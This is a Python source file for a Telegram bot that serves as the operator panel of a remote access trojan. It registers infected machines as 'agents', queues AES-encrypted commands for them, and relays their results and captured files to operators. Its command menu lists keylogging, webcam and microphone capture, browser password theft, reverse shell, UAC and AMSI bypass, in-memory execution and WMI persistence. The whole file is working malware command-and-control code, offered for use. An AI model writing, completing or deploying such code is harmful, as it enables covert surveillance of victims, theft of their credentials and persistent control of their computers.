import asyncio, json, logging, os, re, secrets, string, sys, time, uuid, base64
from datetime import datetime
from logging.handlers import RotatingFileHandler
from pathlib import Path
import aiosqlite
from aiogram import Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup, FSInputFile, Message, CallbackQuery
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiohttp import web
from Crypto.Cipher import AES

T = os.environ.get("PANEL_BOT_TOKEN", "")
S = int(os.environ.get("SUPERADMIN_ID", "0"))
D = Path(os.environ.get("DATA_DIR", "/data"))
D.mkdir(parents=True, exist_ok=True)
DB = str(D / "panel.db")
LOG = str(D / "panel.log")
AD = D / "agents"
AD.mkdir(parents=True, exist_ok=True)
P = int(os.environ.get("PORT", "8080"))

logging.basicConfig(level=logging.INFO, handlers=[RotatingFileHandler(LOG, maxBytes=5*1024*1024, backupCount=3, encoding="utf-8"), logging.StreamHandler(sys.stdout)])
bot = None
dp = Dispatcher()

def _e(t, k):
    c = AES.new(k.replace("-", "")[:32].encode(), AES.MODE_EAX)
    ct, tg = c.encrypt_and_digest(t.encode())
    return base64.b64encode(c.nonce + tg + ct).decode()

SCHEMA = """
CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT NOT NULL);
CREATE TABLE IF NOT EXISTS operators (user_id INTEGER PRIMARY KEY, username TEXT, role TEXT DEFAULT 'operator', created_at REAL, active INTEGER DEFAULT 1);
CREATE TABLE IF NOT EXISTS agents (agent_key TEXT PRIMARY KEY, hostname TEXT, os TEXT, ip TEXT, last_seen REAL DEFAULT 0, created_at REAL DEFAULT 0, operator_id INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS commands (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_key TEXT NOT NULL, type TEXT NOT NULL, payload TEXT NOT NULL, status TEXT DEFAULT 'new', result TEXT, created_at REAL NOT NULL, updated_at REAL);
"""

async def _db():
    async with aiosqlite.connect(DB) as db:
        await db.executescript(SCHEMA)
        for k, v in [("ping_interval", "30"), ("log_retention_days", "7"), ("panel_started_at", str(time.time()))]:
            await db.execute("INSERT OR IGNORE INTO settings(key, value) VALUES(?, ?)", (k, v))
        if S: await db.execute("INSERT OR IGNORE INTO operators(user_id, username, role, created_at, active) VALUES(?, ?, 'admin', ?, 1)", (S, "admin", time.time()))
        await db.commit()

async def _g(k, d=""):
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT value FROM settings WHERE key=?", (k,)); r = await cur.fetchone()
        return r[0] if r else d

async def _o(i):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row; cur = await db.execute("SELECT * FROM operators WHERE user_id=? AND active=1", (i,)); r = await cur.fetchone()
        return dict(r) if r else None

async def _m(a=False):
    kb = InlineKeyboardBuilder()
    kb.button(text="🖥 Подключить", callback_data="menu:connect")
    kb.button(text="📋 Агенты", callback_data="menu:agents")
    kb.button(text="📊 Стат", callback_data="menu:stats")
    kb.button(text="⚙️ Сет", callback_data="menu:settings")
    if a: kb.button(text="👥 Оперы", callback_data="admin:operators")
    kb.adjust(2, 2, 1 if a else 2)
    return kb.as_markup()

async def _ac(k):
    kb = InlineKeyboardBuilder()
    r = [
        ("📸 Скрин", "screenshot"), ("🎥 Запись", "screenrec"), ("⌨️ Кейлог", "keylogger"),
        ("📂 Файлы", "files"), ("💻 Шелл", "shell"), ("📝 Буфер", "clipboard"),
        ("📷 Вебка", "webcam"), ("🎤 Мик", "mic"), ("🪟 Проц", "processes"),
        ("📶 Wi-Fi", "wifi"), ("🔑 Пароли", "browsers"), ("🌐 Гео", "ipgeo"),
        ("🖱 Мышь", "input"), ("🔊 Звук", "volume"), ("🔒 Блок", "lock"),
        ("🔌 Питание", "power"), ("❌ Закрыть", "quit"), ("🗑 Удал", "uninstall"),
        ("💬 Msg", "msgbox"), ("📁 Авто", "autostart"), ("🔄 Обн", "update"),
        ("🛡 UAC", "uac"), ("🧠 AMSI", "amsi"), ("💀 Rev", "revshell"),
        ("👻 Mem", "memexec"), ("🔗 WMI", "persist_wmi"), ("🕵️ Steal", "stealer_adv")
    ]
    for t, c in r: kb.button(text=t, callback_data=f"cmd:{c}:{k}")
    kb.button(text="⬅️ Назад", callback_data="menu:agents")
    kb.adjust(2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1)
    return kb.as_markup()

@dp.message(CommandStart())
async def _start(m: Message):
    a = m.text.split(maxsplit=1)
    if len(a) > 1 and a[1].startswith("agent_"):
        r = a[1][6:]; k = r.split(" ", 1)[0]
        h, o, i = "unk", "unk", "unk"
        if " " in r:
            p = r.split(" ", 1)[1].split("|")
            if len(p) >= 3: h, o, i = p[0].strip(), p[1].strip(), p[2].strip()
        async with aiosqlite.connect(DB) as db:
            await db.execute("UPDATE agents SET hostname=?, os=?, ip=?, last_seen=? WHERE agent_key=?", (h, o, i, time.time(), k))
            await db.commit()
        await m.answer(f"OK {k}")
        return
    op = await _o(m.from_user.id)
    if not op: await m.answer("🔒 No access."); return
    await m.answer(f"🖥 <b>Panel</b>\nRole: <b>{op['role']}</b>", reply_markup=await _m(op["role"] == "admin"))

@dp.callback_query(F.data == "menu:main")
async def _cmm(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if op: await c.message.edit_text("🖥 <b>Panel</b>", reply_markup=await _m(op["role"] == "admin"))
    await c.answer()

@dp.callback_query(F.data == "menu:agents")
async def _ca(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM agents ORDER BY last_seen DESC") if op["role"] == "admin" else await db.execute("SELECT * FROM agents WHERE operator_id=? ORDER BY last_seen DESC", (c.from_user.id,))
        ag = [dict(r) for r in await cur.fetchall()]
    kb = InlineKeyboardBuilder()
    l = ["📋 <b>Agents</b>", ""]
    for i, a in enumerate(ag, 1):
        st = "🟢" if (time.time() - a["last_seen"]) < 90 else "🔴"
        l.append(f"{i}. {st} <b>{a['hostname']}</b> — {a['os']}")
        kb.button(text=f"{i}. {a['hostname']} {st}", callback_data=f"agent:{a['agent_key']}")
    kb.button(text="⬅️ Назад", callback_data="menu:main"); kb.adjust(1)
    await c.message.edit_text("\n".join(l) if ag else "Empty.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data.startswith("agent:"))
async def _cag(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    k = c.data.split(":", 1)[1]
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row; cur = await db.execute("SELECT * FROM agents WHERE agent_key=?", (k,)); a = await cur.fetchone()
    if not a: await c.answer("Not found"); return
    await c.message.edit_text(f"🖥 <b>{a['hostname']}</b>\nKey: <code>{k}</code>\nOS: {a['os']}\nIP: {a['ip']}", reply_markup=await _ac(k))
    await c.answer()

@dp.callback_query(F.data.startswith("cmd:"))
async def _cc(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    _, t, k = c.data.split(":")
    await c.message.edit_text(f"Send:\n<code>/cmd {t} {k} &lt;payload&gt;</code>")
    await c.answer()

@dp.message(Command("cmd"))
async def _cs(m: Message):
    op = await _o(m.from_user.id)
    if not op: return
    p = m.text.split(maxsplit=3)
    if len(p) < 3: await m.answer("Format: /cmd type key payload"); return
    t, k = p[1], p[2]
    ps = p[3] if len(p) > 3 else "{}"
    try: pl = json.loads(ps) if ps.startswith("{") else {"args": ps}
    except: pl = {"args": ps}
    en = _e(json.dumps(pl), k)
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("INSERT INTO commands(agent_key, type, payload, status, created_at) VALUES(?, ?, ?, 'new', ?)", (k, t, en, time.time()))
        cid = cur.lastrowid; await db.commit()
    await m.answer(f"✅ #{cid} queued for {k[:8]}")

@dp.message(F.text.startswith("[PING]"))
async def _cp(m: Message):
    p = m.text.split(" ", 4)
    if len(p) < 5: return
    async with aiosqlite.connect(DB) as db:
        await db.execute("UPDATE agents SET last_seen=? WHERE agent_key=?", (time.time(), p[1]))
        await db.commit()

@dp.message(F.text.startswith("[CMD]"))
async def _ccr(m: Message):
    p = m.text.split()
    if len(p) < 2: return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT id, type, payload FROM commands WHERE agent_key=? AND status='new' ORDER BY id ASC LIMIT 10", (p[1],))
        r = await cur.fetchall()
        if r:
            ids = [x["id"] for x in r]
            await db.execute(f"UPDATE commands SET status='running' WHERE id IN ({','.join('?'*len(ids))})", ids)
            await db.commit()
            await m.answer(json.dumps([dict(x) for x in r]))

@dp.message(F.text.startswith("[RESULT]"))
async def _cr(m: Message):
    p = m.text.split(" ", 3)
    if len(p) < 4: return
    cid, st, rs = int(p[1]), p[2], p[3]
    async with aiosqlite.connect(DB) as db:
        await db.execute("UPDATE commands SET status=?, result=?, updated_at=? WHERE id=?", (st, rs, time.time(), cid))
        cur = await db.execute("SELECT a.operator_id FROM agents a JOIN commands c ON c.agent_key=a.agent_key WHERE c.id=?", (cid,))
        r = await cur.fetchone(); await db.commit()
    if r and bot: await bot.send_message(r[0], f"📨 #{cid} ({st}):\n<pre>{rs[:3500]}</pre>")

@dp.message(F.photo | F.document | F.audio | F.voice | F.video)
async def _cf(m: Message):
    x = re.search(r"\[([0-9a-f]{8})\]", m.caption or "")
    if not x: return
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT operator_id FROM agents WHERE agent_key LIKE ?", (x.group(1) + "%",)); r = await cur.fetchone()
    if r and bot: await m.copy_to(r[0])

async def _h(r): return web.Response(text="ok")
async def _ht():
    a = web.Application(); a.router.add_get("/", _h); a.router.add_get("/healthz", _h)
    r = web.AppRunner(a); await r.setup(); await web.TCPSite(r, "0.0.0.0", P).start()

async def _mn():
    global bot
    await _db()
    bot = Bot(token=T, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    asyncio.create_task(_ht())
    await dp.start_polling(bot)

if __name__ == "__main__":
    try: asyncio.run(_mn())
    except (KeyboardInterrupt, SystemExit): pass